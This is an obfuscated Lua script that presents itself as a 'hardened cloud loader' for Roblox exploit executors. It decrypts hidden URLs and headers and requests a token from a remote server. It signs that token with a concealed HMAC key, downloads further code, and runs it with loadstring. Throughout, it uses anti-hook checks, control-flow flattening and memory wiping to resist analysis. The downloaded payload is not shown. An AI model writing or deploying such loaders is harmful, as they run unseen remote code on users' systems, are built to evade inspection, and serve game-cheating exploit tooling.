-- =====================================================================
--  MUTANOX-BALL HARDENED CLOUD LOADER v4.0
--  Zero-Loadstring-Loader + Split Key Binding + HMAC-SHA256 + CFF + Anti-Hook
-- =====================================================================
return (function()
	local _0x075aaa, _0xcf6d39, _0xa2bb49, _0x445951 = loadstring, string.char, string.byte, table.concat
	local _0x0baf9d, _0x1b1888, _0xcf836a = string.gmatch, tonumber, bit32
	local _0x889be8, _0xe56e40 = request, http_request
	local _0x0ca353, _0x72528d, _0x85320e = debug, islclosure, iscclosure

	local function _0xc0e3cc(fn)
		if type(fn) ~= 'function' then return true end
		if type(_0x72528d) == 'function' then
			local ok, r = pcall(_0x72528d, fn)
			if ok and r == true then return false end
		end
		if type(_0x85320e) == 'function' then
			local ok, r = pcall(_0x85320e, fn)
			if ok and r == false then return false end
		end
		if type(_0x0ca353) == 'table' and type(_0x0ca353.getinfo) == 'function' then
			local ok, info = pcall(_0x0ca353.getinfo, fn)
			if ok and type(info) == 'table' and info.what == 'Lua' then return false end
		end
		return true
	end

	local _bx = _0xcf836a and _0xcf836a.bxor or function(x, y)
		local r, p = 0, 1
		while x > 0 or y > 0 do
			local rx, ry = x % 2, y % 2
			if rx ~= ry then r = r + p end
			x, y, p = (x - rx) / 2, (y - ry) / 2, p * 2
		end
		return r
	end
	local _ba = _0xcf836a.band
	local _bn = _0xcf836a.bnot
	local _rr = _0xcf836a.rrotate
	local _rs = _0xcf836a.rshift

	local _0xbdd234 = {19,118,37,128,147,76,65,176,151,54,89,194,199,226,197,17,1,51,106,61,119,155,156,15,30,243,214,74,85,182,187,254,23,223,145,71,215,42,237,210,127,251,60,6,35,86,218,227,246,29,58,31,21,185,50,77,220,55,110,141,150,20,190,117,212,191,88,135,93,175,163,133,83,80,96,152,249,101,208,32,245,177,172,67,248,107,62,134,144,206,16,174,100,13,92,230,209,143,5,196,170,12,104,9,90,131,115,121,40,43,241,122,49,113,22,162,219,204,73,38,198,232,125,95,252,140,186,173,229,225,64,255,91,201,111,69,216,75,222,68,36,236,192,70,72,108,47,120,195,53,139,11,46,165,161,26,231,166,109,239,146,158,123,87,129,78,200,203,24,228,98,2,180,205,207,178,234,153,130,217,169,52,171,238,137,126,10,250,3,18,138,0,27,181,221,81,233,84,193,188,57,168,154,132,79,164,148,14,183,160,44,4,48,82,142,116,63,240,157,34,112,94,179,99,102,253,7,149,59,56,66,8,114,103,211,189,41,159,33,136,39,167,224,235,202,124,45,213,244,105,247,97,242,28,184,25}
	local _0x765b6f = {}
	for _i = 1, 256 do _0x765b6f[_0xbdd234[_i] + 1] = _i - 1 end

	local _0xdb5810, _0xa8aa8c, _0x2db6a3, _0x813b27, _0xdbc34d = 32751, 34739, 207, 121, 1677681659
	local _0x394f32 = [[
e9eab3d89d5db9af6366336886d8bc17cd78df6d354bdcaec8fa0dda8b4b1dbccf98157bf0dd77e50a979e7b3c20ddaf
653d4e1ad22f8eb7ab40e031a93ab54e4e9efc9a7bb69476f058ebf72e704d2b4e446818f78307900b4374236accc40d
1e9a42978318b5042e3d485c4e5b700ab07ef90321e87fc41ec36d0a923281911b086e469040277fc785224c4d4c39e0
bdff30d692c491458e9e4bebaa9dc2344a3ef782513ea13c29196759b6f4925cffcb6344294cd680e9a7f9100bfdfedc
6ed0bc8abac472690cc962cc4ae5ebd50b5838cf95388a4114cd36e1b291f10c5a31d57af160fbf1dd30dde40618c996
ceb75c109206b685f93e18971d9a0d319471aa1fdc738a3aac295f4436d93872233dbd8fb4d41f11b52a37bd9093fb52
e4bd6258724d9060ff7d6c0719ee886cb083433170fd595932a2bf7593abdc7b5d03f6472d8cea70e3893ab073e78c45
1d86be7a2fafd729f1d66105183b2ae748e9410891ee4c9880b2677ffb1bdeb5f260ca66dc5c4bc208d05704d4cd012f
5a4ff25e9a7af2e1974503a10aa9b9ee7991e743723494d5e52e71aa56a912fcd77406ca5b1ebd6cfc197edff4a0777c
40d618c4a94438b3e7423ccfeaa66976b79138967788727ed78f525d9d5c30588a2ba1159cfe291232c9a997761b0124
c508f4c2407d4ced87d4da993ce20e7d3148d5eabc942336c2822c0f31b393016507f700d68d64dbc831c5bb9f75c7eb
eac4226ce9999f77897287
]]

	local _0x7fd647 = {
		{105,158,206,212,185,171,130,214,193,164,237,73,18,84,55,120},
		{60,121,223,198,165,252,238,159,132,228,164,251,91,18,119,99},
		{0,65,47,53,49,203,128,232,175,218,209,198,172,185,79,21},
		{132,219,206,169,224,197,131,141,191,240,81,71,25,123,110,21}
	}
	local _0xbb6b05 = {243,110,203,130}
	local _0x68f46b = {}
	local _0x68672f = 0
	local _0x5143de = ''
	local _0xf7d0af, _0xf6746f, _0x4863b8, _0x56cd2c, _0xa862ab, _0x67acc6 = '', '', nil, nil, nil, nil
	local _0xed6828 = 59

	local _KC = {
		0x428a2f98, 0x71374491, 0xb5c0fbcf, 0xe9b5dba5, 0x3956c25b, 0x59f111f1, 0x923f82a4, 0xab1c5ed5,
		0xd807aa98, 0x12835b01, 0x243185be, 0x550c7dc3, 0x72be5d74, 0x80deb1fe, 0x9bdc06a7, 0xc19bf174,
		0xe49b69c1, 0xefbe4786, 0x0fc19dc6, 0x240ca1cc, 0x2de92c6f, 0x4a7484aa, 0x5cb0a9dc, 0x76f988da,
		0x983e5152, 0xa831c66d, 0xb00327c8, 0xbf597fc7, 0xc6e00bf3, 0xd5a79147, 0x06ca6351, 0x14292967,
		0x27b70a85, 0x2e1b2138, 0x4d2c6dfc, 0x53380d13, 0x650a7354, 0x766a0abb, 0x81c2c92e, 0x92722c85,
		0xa2bfe8a1, 0xa81a664b, 0xc24b8b70, 0xc76c51a3, 0xd192e819, 0xd6990624, 0xf40e3585, 0x106aa070,
		0x19a4c116, 0x1e376c08, 0x2748774c, 0x34b0bcb5, 0x391c0cb3, 0x4ed8aa4a, 0x5b9cca4f, 0x682e6ff3,
		0x748f82ee, 0x78a5636f, 0x84c87814, 0x8cc70208, 0x90befffa, 0xa4506ceb, 0xbef9a3f7, 0xc67178f2,
	}

	local function _0x74c7d4(msg)
		local bl = #msg * 8
		msg = msg .. _0xcf6d39(0x80)
		while (#msg % 64) ~= 56 do msg = msg .. '\0' end
		msg = msg .. '\0\0\0\0' .. _0xcf6d39(
			math.floor(bl / 16777216) % 256,
			math.floor(bl / 65536) % 256,
			math.floor(bl / 256) % 256,
			bl % 256
		)
		local H = { 0x6a09e667, 0xbb67ae85, 0x3c6ef372, 0xa54ff53a, 0x510e527f, 0x9b05688c, 0x1f83d9ab, 0x5be0cd19 }
		local w = {}
		for i = 1, #msg, 64 do
			for j = 1, 16 do
				local o = i + (j - 1) * 4
				local c1, c2, c3, c4 = _0xa2bb49(msg, o, o + 3)
				w[j] = ((c1 * 16777216) + (c2 * 65536) + (c3 * 256) + c4) % 4294967296
			end
			for j = 17, 64 do
				local u1, u2 = w[j - 15], w[j - 2]
				local s0 = _bx(_rr(u1, 7), _rr(u1, 18), _rs(u1, 3))
				local s1 = _bx(_rr(u2, 17), _rr(u2, 19), _rs(u2, 10))
				w[j] = (w[j - 16] + s0 + w[j - 7] + s1) % 4294967296
			end
			local a, b, c, d, e, f, g, h = H[1], H[2], H[3], H[4], H[5], H[6], H[7], H[8]
			for j = 1, 64 do
				local S1 = _bx(_rr(e, 6), _rr(e, 11), _rr(e, 25))
				local ch = _bx(_ba(e, f), _ba(_bn(e), g))
				local t1 = (h + S1 + ch + _KC[j] + w[j]) % 4294967296
				local S0 = _bx(_rr(a, 2), _rr(a, 13), _rr(a, 22))
				local maj = _bx(_ba(a, b), _ba(a, c), _ba(b, c))
				local t2 = (S0 + maj) % 4294967296
				h = g; g = f; f = e; e = (d + t1) % 4294967296
				d = c; c = b; b = a; a = (t1 + t2) % 4294967296
			end
			H[1] = (H[1] + a) % 4294967296; H[2] = (H[2] + b) % 4294967296
			H[3] = (H[3] + c) % 4294967296; H[4] = (H[4] + d) % 4294967296
			H[5] = (H[5] + e) % 4294967296; H[6] = (H[6] + f) % 4294967296
			H[7] = (H[7] + g) % 4294967296; H[8] = (H[8] + h) % 4294967296
		end
		local out = {}
		for i = 1, 8 do
			local x = H[i]
			out[i] = _0xcf6d39(math.floor(x / 16777216) % 256, math.floor(x / 65536) % 256, math.floor(x / 256) % 256, x % 256)
		end
		return _0x445951(out)
	end

	local function _0xb2d6cc(k, m)
		if #k > 64 then k = _0x74c7d4(k) end
		if #k < 64 then k = k .. string.rep('\0', 64 - #k) end
		local ip, op = {}, {}
		for i = 1, 64 do
			local b = _0xa2bb49(k, i)
			ip[i] = _0xcf6d39(_bx(b, 0x36))
			op[i] = _0xcf6d39(_bx(b, 0x5c))
		end
		local rw = _0x74c7d4(_0x445951(op) .. _0x74c7d4(_0x445951(ip) .. m))
		local hx = {}
		for i = 1, #rw do hx[i] = string.format('%02x', _0xa2bb49(rw, i)) end
		return _0x445951(hx)
	end

	local function _0x613234(t, x)
		pcall(function()
			game:GetService(_0x68f46b[15]):SetCore(_0x68f46b[16], { Title = t, Text = x, Duration = 5 })
		end)
	end

	local _0xeaa82c = 30965
	while _0xeaa82c ~= 0 do
		if _0xeaa82c == 23527 then
			_0xed6828 = (_0xed6828 * 196) % 256
			_0xeaa82c = 0
		elseif _0xeaa82c == 30965 then
			if not game:IsLoaded() then game.Loaded:Wait() end
			if not (_0xc0e3cc(_0x075aaa) and _0xc0e3cc(_0xcf6d39) and _0xc0e3cc(_0xa2bb49) and _0xc0e3cc(_0x445951) and _0xc0e3cc(_0x889be8) and _0xc0e3cc(_0xe56e40) and _0xc0e3cc(pcall) and _0xc0e3cc(task.spawn)) then
				return
			end
			if getmetatable(string) ~= nil or (_0xcf6d39(65) ~= ('').char(65)) then
				return
			end
			_0xa862ab = request or http_request or (syn and syn.request) or (fluxus and fluxus.request)
			if ((_0xed6828 * _0xed6828 + _0xed6828) % 2) == 0 then
				_0xeaa82c = 81429
			else
				_0xeaa82c = 23527
			end
		elseif _0xeaa82c == 81429 then
			local _pv = _bx(_bx(_bx(_0xdb5810 % 256, _0xa8aa8c % 256), _0x2db6a3 % 256), _0x813b27 % 256)
			local _km = (_0xa8aa8c % 97) + 3
			local _kb = _0x2db6a3 % 256
			local _h = 2166136261
			local _raw, _idx = {}, 0
			for _hx in _0x0baf9d(_0x394f32, '%x%x') do
				local _c = _0x1b1888(_hx, 16)
				local _m1 = (_0xdb5810 + (_idx * 7) + ((_idx % 31) * _km) + _pv) % 256
				local _ks = _bx(_bx(_m1, _kb), (_0x813b27 + (_idx % 17)) % 256)
				local _sb = _bx(_bx(_c, _pv), (_0x813b27 + _idx) % 256)
				local _p = _bx(_0x765b6f[_sb + 1], _ks)
				_pv = _c
				_idx = _idx + 1
				_raw[_idx] = _p
				local _lo = _h % 256
				_h = (_h - _lo) + _bx(_lo, _p)
				_h = (((_h % 256) * 16777216) + (_h * 403)) % 4294967296
			end
			for _i = 1, 256 do _0xbdd234[_i] = nil; _0x765b6f[_i] = nil end
			_0xbdd234, _0x765b6f, _0x394f32 = nil, nil, nil
			if _h ~= _0xdbc34d then
				for _i = 1, _idx do _raw[_i] = nil end
				return
			end
			_0x68672f = _h
			local _pos, _slot = 1, 1
			while _pos <= _idx do
				local _len = (_raw[_pos] * 256) + _raw[_pos + 1]
				local _buf = {}
				for _j = 1, _len do
					_buf[_j] = _0xcf6d39(_raw[_pos + 1 + _j])
				end
				_0x68f46b[_slot] = _0x445951(_buf)
				_slot = _slot + 1
				_pos = _pos + 2 + _len
			end
			for _i = 1, _idx do _raw[_i] = nil end
			if type(_0xa862ab) ~= 'function' then
				_0x5143de = _0x68f46b[18]
				_0xeaa82c = 24790
			else
				if shared[_0x68f46b[21]] then
					pcall(shared[_0x68f46b[21]])
					task.wait(0.15)
				end
				shared[_0x68f46b[22]] = { [_0x68f46b[23]] = _0x68f46b[3] }
				_0xeaa82c = 62659
			end
		elseif _0xeaa82c == 62659 then
			local _ok, _r = pcall(function()
				return _0xa862ab({
					Url = _0x68f46b[2],
					Method = _0x68f46b[5],
					Headers = {
						[_0x68f46b[6]] = _0x68f46b[4],
						[_0x68f46b[7]] = _0x68f46b[8],
						[_0x68f46b[9]] = _0x68f46b[10],
						[_0x68f46b[11]] = _0x68f46b[12],
					},
				})
			end)
			if not _ok or type(_r) ~= 'table' or _r.StatusCode ~= 200 or type(_r.Body) ~= 'string' then
				_0x5143de = _0x68f46b[19]
				_0xeaa82c = 24790
			else
				_0xf7d0af = _r.Body:match('^%s*(.-)%s*$')
				_0xeaa82c = 84813
			end
		elseif _0xeaa82c == 84813 then
			local _kp = {}
			local _ki = 1
			for _f = 1, 4 do
				local _hb = math.floor(_0x68672f / (2 ^ ((_f - 1) * 8))) % 256
				local _arr = _0x7fd647[_f]
				local _mk = _0xbb6b05[_f]
				for _j = 1, #_arr do
					_kp[_ki] = _0xcf6d39(_bx(_bx(_arr[_j], _hb), (_mk + ((_j - 1) * 13)) % 256))
					_arr[_j] = nil
					_ki = _ki + 1
				end
				_0x7fd647[_f] = nil
			end
			_0x67acc6 = _0x445951(_kp)
			for _i = 1, #_kp do _kp[_i] = nil end
			_0xf6746f = _0xb2d6cc(_0x67acc6, _0xf7d0af)
			_0x67acc6 = nil
			_0xeaa82c = 47364
		elseif _0xeaa82c == 47364 then
			local _ok, _r = pcall(function()
				return _0xa862ab({
					Url = _0x68f46b[1],
					Method = _0x68f46b[5],
					Headers = {
						[_0x68f46b[13]] = _0xf7d0af,
						[_0x68f46b[14]] = _0xf6746f,
						[_0x68f46b[6]] = _0x68f46b[4],
						[_0x68f46b[7]] = _0x68f46b[8],
						[_0x68f46b[9]] = _0x68f46b[10],
						[_0x68f46b[11]] = _0x68f46b[12],
					},
				})
			end)
			_0xf7d0af, _0xf6746f = nil, nil
			if not _ok or type(_r) ~= 'table' or _r.StatusCode ~= 200 or type(_r.Body) ~= 'string' or #_r.Body < 1000 then
				_0x5143de = _0x68f46b[20]
				_0xeaa82c = 24790
			else
				_0x56cd2c = _r.Body
				_r = nil
				_0xeaa82c = 74274
			end
		elseif _0xeaa82c == 74274 then
			if not _0xc0e3cc(_0x075aaa) then
				_0x56cd2c = nil
				return
			end
			local _fn = _0x075aaa(_0x56cd2c)
			_0x56cd2c = nil
			for _i = 1, #_0x68f46b do _0x68f46b[_i] = nil end
			_0x68f46b, _0x7fd647, _0xbb6b05 = nil, nil, nil
			pcall(collectgarbage, 'step', 250)
			if type(_fn) == 'function' then
				task.spawn(_fn)
			end
			_0xeaa82c = 0
		elseif _0xeaa82c == 24790 then
			_0x613234(_0x68f46b[17], _0x5143de)
			for _i = 1, #_0x68f46b do _0x68f46b[_i] = nil end
			_0x68f46b, _0x7fd647, _0xbb6b05 = nil, nil, nil
			pcall(collectgarbage, 'step', 250)
			_0xeaa82c = 0
		else
			_0xeaa82c = 0
		end
	end
end)()
